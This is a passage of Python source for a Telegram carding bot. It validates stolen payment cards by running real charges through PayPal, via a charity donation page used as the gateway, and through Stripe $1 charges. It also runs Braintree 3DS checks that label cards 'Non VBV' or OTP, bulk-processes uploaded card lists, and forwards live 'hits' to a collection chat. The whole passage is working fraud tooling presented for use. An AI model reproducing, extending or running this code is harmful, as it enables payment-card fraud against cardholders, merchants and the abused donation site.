                return pr
        if len(text_strip) < 100:
            return "PAYER_ACTION_REQUIRED"
        return text_strip[:200]

    def Charge(self, ccx):
        try:
            if not self.is_valid_gateway:
                return "INVALID_GATEWAY"
            parts = ccx.strip().split("|")
            if len(parts) < 4:
                return "Invalid card format"
            n, mm, yy, cvc = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
            if "20" in yy:
                yy = yy.split("20")[1]
            expiry = f"20{yy}-{mm}"
            order_id, err = self._create_order()
            if not order_id:
                return f"Create Order Failed: {err}" if err else "Create Order Failed"
            auth_tokens = []
            if self.client_token:
                auth_tokens.append(self.client_token)
            if self.access_token:
                auth_tokens.append(self.access_token)
            if self.client_id:
                auth_tokens.append(self.client_id)
            confirm_json = {}
            confirm_text = ""
            for auth_token in auth_tokens:
                he4 = {'authorization': f'Bearer {auth_token}', 'paypal-client-metadata-id': self.client_id or '', 'user-agent': self.uu.random}
                da3 = {'payment_source': {'card': {'number': n, 'expiry': expiry, 'security_code': cvc, 'attributes': {'verification': {'method': 'SCA_WHEN_REQUIRED'}}}}, 'application_context': {'vault': False}}
                try:
                    confirm_res = self.r.post(f'https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source', headers=he4, json=da3, timeout=15)
                    confirm_text = confirm_res.text
                    if confirm_res.status_code == 200:
                        try:
                            confirm_json = confirm_res.json()
                        except:
                            confirm_json = {}
                        break
                except:
                    continue
            if isinstance(confirm_json, dict):
                if 'details' in confirm_json and len(confirm_json['details']) > 0:
                    detail = confirm_json['details'][0]
                    issue = detail.get('issue', '')
                    description = detail.get('description', '')
                    if issue:
                        if issue == 'ORDER_NOT_APPROVED':
                            return "Payer cannot pay for this transaction."
                        if description:
                            return f"{issue}: {description}"
                        return issue
                if 'name' in confirm_json:
                    name = confirm_json.get('name', '')
                    if name in PAYPAL_RESPONSES:
                        msg = confirm_json.get('message', '')
                        if msg:
                            return f"{name}: {msg}"
                        return name
            approve_res = self._approve_order(order_id)
            text = approve_res.text if approve_res else ''
            if text:
                return self._clean_response(text)
            return "DECLINED"
        except Exception as e:
            return f"Error: {e}"

async def check_card_api(card_full, gateway_url):
    async with api_semaphore:
        try:
            loop = asyncio.get_event_loop()
            def run_check():
                pp_engine = PayPalCommerce(target_url=gateway_url if gateway_url else 'https://www.sandiegoyokohamasistercity.org/donations/donation-form/')
                return pp_engine.Charge(card_full)
            result_raw = await loop.run_in_executor(None, run_check)
            await asyncio.sleep(0.5)
            result = str(result_raw)
            result_lower = result.lower()
            if result.startswith("CHARGE"):
                return "approved", result_raw
            elif "insufficient" in result_lower:
                return "live", result_raw
            else:
                if result.startswith("Error:"):
                    result = result.replace("Error:", "").strip()
                if result and result != "DECLINED":
                    return "declined", result
                return "declined", "Declined"
        except Exception as e:
            return "declined", f"Error: {e}"

# ==================== Stripe ====================
def check_stripe_sync(card, key_id="1"):
    try:
        if not STRIPE_KEYS:
            return "No Stripe keys"
        key = STRIPE_KEYS.get(str(key_id))
        if not key:
            return f"Key {key_id} not found"
        pk = key.get("pk", "")
        sk = key.get("sk", "")
        if not pk or not sk:
            return f"Key {key_id}: Invalid keys"
        parts = card.strip().split("|")
        if len(parts) != 4:
            return "INVALID FORMAT"
        cc_number, exp_month, exp_year, cvc = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(exp_year) == 2:
            exp_year = "20" + exp_year
        session = requests.Session()
        session.verify = False
        headers = {"Authorization": f"Bearer {pk}", "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0"}
        data = {"card[number]": cc_number, "card[exp_month]": exp_month, "card[exp_year]": exp_year, "card[cvc]": cvc}
        r = session.post("https://api.stripe.com/v1/tokens", headers=headers, data=data, timeout=30)
        if r.status_code != 200:
            error = r.json().get("error", {})
            error_msg = error.get("message", "Unknown")
            decline_code = error.get("decline_code", "")
            error_code = error.get("code", "")
            if decline_code:
                return f"Key {key_id} | {decline_code}: {error_msg}"
            elif error_code:
                return f"Key {key_id} | {error_code}: {error_msg}"
            else:
                return f"Key {key_id} | {error_msg[:50]}"
        token_id = r.json()["id"]
        headers = {"Authorization": f"Bearer {sk}", "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0"}
        data = {"amount": "100", "currency": "usd", "source": token_id, "description": "WAFA"}
        r = session.post("https://api.stripe.com/v1/charges", headers=headers, data=data, timeout=30)
        if r.status_code == 200:
            status = r.json().get("status", "")
            if status == "succeeded":
                return f"Key {key_id} | CHARGE $1"
            elif status in ["pending", "processing"]:
                return f"Key {key_id} | LIVE"
            else:
                return f"Key {key_id} | {status}"
        else:
            error = r.json().get("error", {})
            error_msg = error.get("message", "Unknown")
            decline_code = error.get("decline_code", "")
            error_code = error.get("code", "")
            if decline_code:
                return f"Key {key_id} | {decline_code}: {error_msg}"
            elif error_code:
                return f"Key {key_id} | {error_code}: {error_msg}"
            else:
                return f"Key {key_id} | {error_msg[:50]}"
    except Exception as e:
        return f"Key {key_id} | Error: {str(e)[:50]}"
    finally:
        try:
            session.close()
        except:
            pass

# ==================== Hit Sender (PayPal & Stripe Only) ====================
async def send_hit(chat_id, hit_counter, username, status_text, response, gateway_name):
    hit_text = f"""⚡ 𝗵𝗶𝘁 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱 #{hit_counter} 📌
- - - - - - - - - - - - - - - - - - - - - -
⚡ 𝐔𝐬𝐞𝐫: @{username}
⚡ 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
⚡ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: {gateway_name}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1"""
    try:
        bot.send_message(HIT_CHAT_ID, premium_emoji(hit_text))
    except:
        pass

# ==================== Formatters ====================
async def format_response(card_full, status, response, taken, gateway_url, gateway_num, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    if status == "approved":
        status_emoji = "🔥"
        status_text = "Charge"
    elif status == "live":
        status_emoji = "💵"
        status_text = "Insufficient Funds"
    else:
        status_emoji = "❌"
        status_text = "Declined"
    gateway_info = ""
    if gateway_url and gateway_num:
        gateway_info = f"\n🔗 𝐆𝐚𝐭𝐞 #{gateway_num}: <code>{gateway_url}</code>"
    return premium_emoji(f"""💳 #PayPal [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{response}</code>
{status_emoji} 𝗦𝘁𝗮𝘁𝘂𝘀 : {status_text}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status}){gateway_info}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_stripe_response(card_full, result, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    result_upper = str(result).upper()
    if "CHARGE" in result_upper or "SUCCEEDED" in result_upper:
        status_emoji = "🔥"
        status_text = "Charge $1"
    elif "INSUFFICIENT" in result_upper:
        status_emoji = "💵"
        status_text = "Insufficient Funds"
    elif "LIVE" in result_upper:
        status_emoji = "💵"
        status_text = "Live"
    else:
        status_emoji = "❌"
        status_text = "Declined"
    return premium_emoji(f"""💳 #Stripe [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{result}</code>
{status_emoji} 𝗦𝘁𝗮𝘁𝘂𝘀 : {status_text}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_braintree_response(card_full, result_dict, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result_dict.get('status', 'ERROR')
    message = result_dict.get('message', '')

    if message == 'authenticate_successful':
        display_status = 'Passed'
        status_emoji = '✅'
    elif message == 'authenticate_attempt_successful':
        display_status = 'Passed (Attempt)'
        status_emoji = '✅'
    elif message == 'challenge_required':
        display_status = 'OTP'
        status_emoji = '🔐'
    elif message == 'authenticate_frictionless_failed':
        display_status = 'Failed'
        status_emoji = '⚠️'
    elif message == 'authenticate_rejected':
        display_status = 'Non VBV'
        status_emoji = '🚫'
    elif message == 'lookup_card_error':
        display_status = 'Not Enrolled'
        status_emoji = '⚠️'
    elif status == 'ERROR':
        display_status = 'Error'
        status_emoji = '❌'
    else:
        display_status = message or 'Unknown'
        status_emoji = '❓'

    return premium_emoji(f"""💳 #brantree_3ds [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{status_emoji} 𝗦𝘁𝗮𝘁𝘂𝘀 : {display_status}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

# ==================== File Processing (Braintree) ====================
async def process_braintree_file(file_path, chat_id, gateway_name="Braintree 3DS", username="Unknown"):
    user_id = chat_id
    stop_users[user_id] = False
    try:
        passed_count = 0
        otp_count = 0
        declined_count = 0
        not_enrolled_count = 0
        failed_count = 0
        error_count = 0
        card_counter = 0
        approved_cards = []
        panel_msg = bot.send_message(chat_id, premium_emoji("💳 Braintree 3DS Checking..."))
        loop = asyncio.get_event_loop()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            all_cards = f.readlines()
        valid_cards = []
        for line in all_cards:
            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
            if match:
                valid_cards.append(match[0])
        total_cards = len(valid_cards)
        if total_cards == 0:
            bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        user_status = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                break
            card_counter += 1
            start_time = time.time()
            result_dict = await loop.run_in_executor(None, bt_checker.check_card, card_full)
            taken = round(time.time() - start_time, 2)
            status = result_dict.get('status', 'ERROR')
            message = result_dict.get('message', '')
            enrolled = result_dict.get('enrolled', 'N/A')
            if status == 'PASSED':
                passed_count += 1
                approved_cards.append(f"{card_full} | PASSED | {message} | Enrolled: {enrolled}")
                text = await format_braintree_response(card_full, result_dict, taken, username, user_status, "Mass")
                bot.send_message(chat_id, text)
            elif status == 'OTP_REQUIRED':
                otp_count += 1
                approved_cards.append(f"{card_full} | OTP_REQUIRED | {message} | Enrolled: {enrolled}")
                text = await format_braintree_response(card_full, result_dict, taken, username, user_status, "Mass")
                bot.send_message(chat_id, text)
            elif status == 'DECLINED':
                declined_count += 1
            elif status == 'NOT_ENROLLED':
                not_enrolled_count += 1
            elif status == 'FAILED':
                failed_count += 1
            else:
                error_count += 1
            markup = types.InlineKeyboardMarkup()
            markup.add(types.InlineKeyboardButton("🛑 STOP", callback_data=f"stop_mass_{user_id}"))
            emoji = STATUS_EMOJI.get(status, '❓')
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
{emoji} 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{status}: {message[:60]}</code>
- - - - - - - - - - - - - - - -
✅ 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝: <code>{passed_count + otp_count}</code>
🚫 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined_count}</code>
⚠️ 𝐍𝐨𝐭 𝐄𝐧𝐫𝐨𝐥𝐥𝐞𝐝: <code>{not_enrolled_count}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{card_counter}/{total_cards}</code>"""
            try:
                bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except:
                pass
            await asyncio.sleep(1)
        bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {card_counter}\n✅ Approved: {passed_count + otp_count} (PASSED: {passed_count} | OTP: {otp_count})\n🚫 Declined: {declined_count}\n⚠️ Not Enrolled: {not_enrolled_count}"))
        if approved_cards:
            approved_file = f"approved_{user_id}_{int(time.time())}.txt"
            with open(approved_file, 'w', encoding='utf-8') as f:
                f.write("\n".join(approved_cards))
            with open(approved_file, 'rb') as f:
                bot.send_document(chat_id, f, caption=premium_emoji(f"✅ 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 𝐂𝐚𝐫𝐝𝐬\n📊 Total: <code>{len(approved_cards)}</code>\n🔐 OTP: {otp_count} | ✅ PASSED: {passed_count}"))
            os.remove(approved_file)
        try:
            os.remove(file_path)
        except:
            pass
    except Exception as e:
        bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

# ==================== File Processing (PayPal) ====================
async def process_paypal_file(file_path, chat_id, gateway_name="PayPal", username="Unknown"):
    global gateway_index, hit_counter
    user_id = chat_id
    stop_users[user_id] = False
    try:
        approved = live = declined = 0
        card_counter = 0
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            all_cards = f.readlines()
        valid_cards = []
        for line in all_cards:
            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
            if match:
                valid_cards.append(match[0])
        total_cards = len(valid_cards)
        if total_cards == 0:
            bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        panel_msg = bot.send_message(chat_id, premium_emoji("🎯 Start Checking..."))
        user_status = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            card_counter += 1
            start_time = time.time()
            gateway_num = 0
            gateway_url = None
            if GATEWAYS:
                gateway_num = ((card_counter - 1) % len(GATEWAYS)) + 1
                gateway_url = GATEWAYS[(card_counter - 1) % len(GATEWAYS)]
            status, response = await check_card_api(card_full, gateway_url)
            taken = round(time.time() - start_time, 2)
            if status == "approved":
                approved += 1
                text = await format_response(card_full, status, response, taken, gateway_url, gateway_num, username, user_status, "Mass")
                msg = bot.send_message(chat_id, text)
                try:
                    bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except:
                    pass
                hit_counter += 1
                status_text = "🔥 Charge" if "CHARGE" in str(response).upper() else "🔥 Approved"
                await send_hit(chat_id, hit_counter, username, status_text, response, gateway_name)
            elif status == "live":
                live += 1
                text = await format_response(card_full, status, response, taken, gateway_url, gateway_num, username, user_status, "Mass")
                bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Insufficient Funds", response, gateway_name)
            else:
                declined += 1
            markup = types.InlineKeyboardMarkup()
            markup.add(types.InlineKeyboardButton("🛑 STOP", callback_data=f"stop_mass_{user_id}"))
            panel = f"""⚡ {gateway_name}
🔗 𝐆𝐚𝐭𝐞 #{gateway_num if gateway_num else 'N/A'}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{approved}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{card_counter}/{total_cards}</code>"""
            try:
                bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except:
                pass
            await asyncio.sleep(1)
        bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {card_counter} | 🔥 {approved} | 💵 {live} | ❌ {declined}"))
    except Exception as e:
        bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

# ==================== File Processing (Stripe) ====================
async def process_stripe_file(file_path, chat_id, gateway_name="Stripe", username="Unknown"):
    global hit_counter
    if not STRIPE_KEYS:
        bot.send_message(chat_id, premium_emoji("❌ No Stripe keys."))
        return
    user_id = chat_id
    stop_users[user_id] = False
    try:
        approved = live = declined = 0
        card_counter = 0
        panel_msg = bot.send_message(chat_id, premium_emoji("💳 Stripe Checking..."))
        loop = asyncio.get_event_loop()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            all_cards = f.readlines()
        valid_cards = []
        for line in all_cards:
            match = re.findall(r'\d{12,16}\|\d{2}\|\d{2,4}\|\d{3,4}', line)
            if match:
                valid_cards.append(match[0])
        total_cards = len(valid_cards)
        user_status = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            card_counter += 1
            start_time = time.time()
            keys_list = list(STRIPE_KEYS.keys())
            total_keys = len(keys_list)
            if total_keys == 0:
                bot.send_message(chat_id, premium_emoji("❌ No Stripe keys."))
                return
            key_id = keys_list[(card_counter - 1) % total_keys]
            result = await loop.run_in_executor(None, check_stripe_sync, card_full, key_id)
            taken = round(time.time() - start_time, 2)
            result_upper = str(result).upper()
            if "CHARGE" in result_upper:
                approved += 1
                text = await format_stripe_response(card_full, result, taken, username, user_status, "Mass")
                msg = bot.send_message(chat_id, text)
                try:
                    bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except:
                    pass
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "🔥 Charge", result, gateway_name)
            elif "INSUFFICIENT" in result_upper or "LIVE" in result_upper:
                live += 1
                text = await format_stripe_response(card_full, result, taken, username, user_status, "Mass")
                bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Insufficient Funds", result, gateway_name)
            else:
                declined += 1
            markup = types.InlineKeyboardMarkup()
            markup.add(types.InlineKeyboardButton("🛑 STOP", callback_data=f"stop_mass_{user_id}"))
            panel = f"""⚡ {gateway_name}
🔑 𝐊𝐞𝐲 #{key_id}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{result[:80]}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{approved}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{card_counter}/{total_cards}</code>"""
            try:
                bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except:
                pass
            await asyncio.sleep(1)
        bot.send_message(chat_id, premium_emoji("🚀 Stripe complete."))
    except Exception as e:
        bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

# ==================== Start & Buttons ====================
@bot.message_handler(commands=['start'])
def start(message):
    if banned_guard(message): return
    user_id = message.from_user.id
    ALL_USERS.add(user_id)
    username = message.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{username} ⚡\n- - - - - - - - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    keyboard = {
        "inline_keyboard": [
            [
                {"text": "Gateways Auth", "callback_data": "auth_panel", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]},
                {"text": "Gateways Charge", "callback_data": "check_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["GATE"]}
            ],
            [
                {"text": "Plans", "callback_data": "vip_cmds", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["VIP"]},
                {"text": "Tools", "callback_data": "tools_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["TOOLS"]}
            ],
            [
                {"text": "My Account", "callback_data": "my_account", "style": "danger", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["ADMIN"]}
            ]
        ]
    }
    bot.send_message(message.chat.id, text, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "auth_panel")
def auth_panel_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("🔐 AUTH GATEWAYS:\n\n💳 Braintree 3DS\nSend card:\n<code>/vbv [card]</code>\n\nExample:\n<code>/vbv 4111111111111111|12|25|123</code>")
    back_btn = [{"text": "Back", "callback_data": "back_start", "style": "danger"}]
    keyboard = {"inline_keyboard": [back_btn]}
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "tools_panel")
def tools_panel_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("🔧 TOOLS:\n\n🧹 /clean — تنظيف الملفات\n📁 /split [number] — تقسيم الملف\n🔍 /bin [prefix] — بحث عن البطاقات بالبادئة")
    back_btn = [{"text": "Back", "callback_data": "back_start", "style": "danger"}]
    keyboard = {"inline_keyboard": [back_btn]}
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "my_account")
def my_account_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    username = call.from_user.username or "No Username"
    user_status = get_user_status(call.from_user.id)
    text = premium_emoji(f"👤 MY ACCOUNT:\n🆔 ID: <code>{call.from_user.id}</code>\n👤 Username: @{username}\n💎 Status: {user_status}")
    back_btn = [{"text": "Back", "callback_data": "back_start", "style": "danger"}]
    keyboard = {"inline_keyboard": [back_btn]}
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "back_start")
def back_start_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    username = call.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{username} ⚡\n- - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    keyboard = {
        "inline_keyboard": [
            [
                {"text": "Gateways Auth", "callback_data": "auth_panel", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]},
                {"text": "Gateways Charge", "callback_data": "check_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["GATE"]}
            ],
            [
                {"text": "Plans", "callback_data": "vip_cmds", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["VIP"]},
                {"text": "Tools", "callback_data": "tools_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["TOOLS"]}
            ],
            [
                {"text": "My Account", "callback_data": "my_account", "style": "danger", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["ADMIN"]}
            ]
        ]
    }
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "vip_cmds")
def vip_cmds_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("💎 PLANS:\n\n🚧 البوت قيد التطوير\nلم يتم فتح أسعار الاشتراك بعد\n\n🤖 FREE COMMANDS:\n• /start\n• /cmds\n• /pp [card]\n• /st [card]\n• /vbv [card]\n• /bin [prefix]\n• /clean\n• /split [num]\n• /stop\n• /code [key]")
    back_btn = [{"text": "Back", "callback_data": "back_start", "style": "danger"}]
    keyboard = {"inline_keyboard": [back_btn]}
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "check_panel")
def check_panel_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("💳 Choose check type:")
    keyboard = {
        "inline_keyboard": [
            [{"text": "PayPal", "callback_data": "check_paypal", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["PAYPAL"]}],
            [{"text": "Stripe", "callback_data": "check_stripe", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["STRIPE"]}],
            [{"text": "Back", "callback_data": "back_start", "style": "danger"}]
        ]
    }
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=json.dumps(keyboard))

@bot.callback_query_handler(func=lambda call: call.data == "check_paypal")
def check_paypal_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("💳 Send card:\n<code>/pp [card]</code>")
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id)

@bot.callback_query_handler(func=lambda call: call.data == "check_stripe")
def check_stripe_cb(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id)
    text = premium_emoji("💳 Send card:\n<code>/st [card]</code>")
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id)

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_mass_"))
def stop_mass_callback(call):
    if banned_guard(call.message): return
    bot.answer_callback_query(call.id, "🛑 Stopping...")
    user_id = int(call.data.split("_")[2])
    stop_users[user_id] = True

# ==================== Commands ====================
@bot.message_handler(commands=['pp'])
def pp(message):
    if banned_guard(message): return
    global hit_counter, gateway_index
    user_id = message.from_user.id
    ALL_USERS.add(user_id)
    if user_id not in ADMINS and (user_id not in VIP_USERS or VIP_USERS[user_id] < time.time()):
        now = time.time()
        if now - last_check_time.get(user_id, 0) < ANTI_SPAM_SECONDS:
            bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s."))
            return
        last_check_time[user_id] = now
    args = message.text.split()[1:]
    if not args:
        bot.reply_to(message, premium_emoji("💡 Usage: <code>/pp [card]</code>"))
        return
    card_full = " ".join(args)
    gateway_num = 0
    gateway_url = None
    gateway_name = "PayPal"
    if GATEWAYS:
        gateway_num = (gateway_index % len(GATEWAYS)) + 1
        gateway_url = GATEWAYS[gateway_index % len(GATEWAYS)]
        gateway_index += 1
    msg = bot.reply_to(message, premium_emoji("💳 Checking..."))
    start_time = time.time()
    status, response = asyncio.run(check_card_api(card_full, gateway_url))
    taken = round(time.time() - start_time, 2)
    username = message.from_user.username or message.from_user.first_name or "Unknown"
    user_status = get_user_status(user_id)
    text = asyncio.run(format_response(card_full, status, response, taken, gateway_url, gateway_num, username, user_status, "Single"))
    bot.edit_message_text(text, message.chat.id, msg.message_id)
    if status == "approved" or status == "live":
        hit_counter += 1
        if status == "approved":
            status_text = "🔥 Charge" if "CHARGE" in str(response).upper() else "🔥 Approved"
        else:
            status_text = "💵 Insufficient Funds"
        asyncio.run(send_hit(message.chat.id, hit_counter, username, status_text, response, gateway_name))

@bot.message_handler(commands=['st'])
def st_check(message):
    if banned_guard(message): return
    global hit_counter
    user_id = message.from_user.id
    ALL_USERS.add(user_id)
    if user_id not in ADMINS and (user_id not in VIP_USERS or VIP_USERS[user_id] < time.time()):
        now = time.time()
        if now - last_check_time.get(user_id, 0) < ANTI_SPAM_SECONDS:
            bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s."))
            return
        last_check_time[user_id] = now
    if not STRIPE_KEYS:
        bot.reply_to(message, premium_emoji("❌ No Stripe keys."))
        return
    args = message.text.split()[1:]
    if not args:
        bot.reply_to(message, premium_emoji("💡 Usage: <code>/st [card]</code>"))
        return
    card = args[0]
    msg = bot.reply_to(message, premium_emoji("💳 Checking..."))
    start_time = time.time()
    result = check_stripe_sync(card)
    taken = round(time.time() - start_time, 2)
    username = message.from_user.username or message.from_user.first_name or "Unknown"
    user_status = get_user_status(user_id)
    text = asyncio.run(format_stripe_response(card, result, taken, username, user_status, "Single"))
    bot.edit_message_text(text, message.chat.id, msg.message_id)
    result_upper = str(result).upper()
    if "CHARGE" in result_upper or "SUCCEEDED" in result_upper:
        hit_counter += 1
        asyncio.run(send_hit(message.chat.id, hit_counter, username, "🔥 Charge", result, "Stripe"))
    elif "INSUFFICIENT" in result_upper or "LIVE" in result_upper:
        hit_counter += 1
        asyncio.run(send_hit(message.chat.id, hit_counter, username, "💵 Insufficient Funds", result, "Stripe"))

@bot.message_handler(commands=['vbv'])
def vbv_check(message):
    if banned_guard(message): return
    user_id = message.from_user.id
    ALL_USERS.add(user_id)
